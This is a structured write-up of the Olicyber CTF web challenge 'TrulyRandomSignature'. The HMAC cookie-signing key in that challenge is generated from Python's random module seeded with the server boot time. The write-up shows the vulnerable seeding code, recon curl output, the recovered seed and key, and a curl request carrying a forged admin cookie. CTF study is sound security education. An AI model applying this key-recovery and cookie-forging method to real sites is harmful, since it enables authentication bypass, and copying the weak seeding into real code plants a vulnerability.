# TrulyRandomSignature

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6E201F2D9168C746`
> Repository: AnouarVision/ctf-writeups
> Original path: Olicyber/OIC/Web Security/24 - TrulyRandomSignature/writeup-en.md
> Source: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/24%20-%20TrulyRandomSignature/writeup-en.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Having only a cookie with the username is not secure enough, so we decided to sign it! Now it's impossible for someone to modify it without invalidating the signature! Note: if you think you've understood but can't get the flag, check that your Python version matches the server's. The site signs the cookie user=not_admin with HMAC-SHA256 using a key randomly generated at boot. The goal is to forge a user=admin cookie with a valid signature to access /admin and retrieve the flag.

## Concept

From app.py: The seed is the UTC timestamp (seconds) of the server boot time. From the X-Uptime header we know how long the server has been running → we can reconstruct the exact boot time and brute-force nearby seconds until the generated signature matches the known one.

## Objective

Reproduce the documented solution for TrulyRandomSignature and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Initial reconnaissance
- 1. Initial reconnaissance (command 2)
- 2. Vulnerability — Predictable `random` seed
- 3. Exploit

## Tools

curl, python

## Phases

### recon: 1. Initial reconnaissance

Response:

```bash
curl -si "http://trulyrandomsignature.challs.olicyber.it/"
```

### recon: 1. Initial reconnaissance (command 2)

Response:

Documented artifact:
X-Uptime: 7036909
Date: Sun, 05 Apr 2026 21:04:21 GMT
Set-Cookie: user=not_admin
Set-Cookie: signature=8df8d5bb43380b88a569bc4e601dca18ad18077a22e23f27e3f9e30c0c1ee819

### analysis: 2. Vulnerability — Predictable `random` seed

From app.py: The seed is the UTC timestamp (seconds) of the server boot time. From the X-Uptime header we know how long the server has been running → we can reconstruct the exact boot time and brute-force nearby seconds until the generated signature matches the known one.

```python
seed = datetime.utcnow().strftime('%Y-%m-%d %H:%M:%S')
random.seed(seed)
SUPER_SECRET_KEY = get_random_string(32)
```

### exploitation: 3. Exploit

Exploit script: trulyrandomsign.py Output: Access /admin with the forged cookie:

```bash
curl -si "http://trulyrandomsignature.challs.olicyber.it/admin" \
  --cookie "user=admin; signature=95848dbc4277a386606ee9ec39db126e66da72f64afd1ef6ac32c508109c4340"
```

**Expected:** Seed: 2026-01-14 10:22:31
Key: ukgsiftrxuqiachnbtsawzuglhtjykgm
Admin signature: 95848dbc4277a386606ee9ec39db126e66da72f64afd1ef6ac32c508109c4340

## Source

- Repository: `AnouarVision/ctf-writeups`
- Path: `Olicyber/OIC/Web Security/24 - TrulyRandomSignature/writeup-en.md`
- Commit: `dff6609cbff33e8f116a5157790641860c4357a0`
- URL: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/24%20-%20TrulyRandomSignature/writeup-en.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
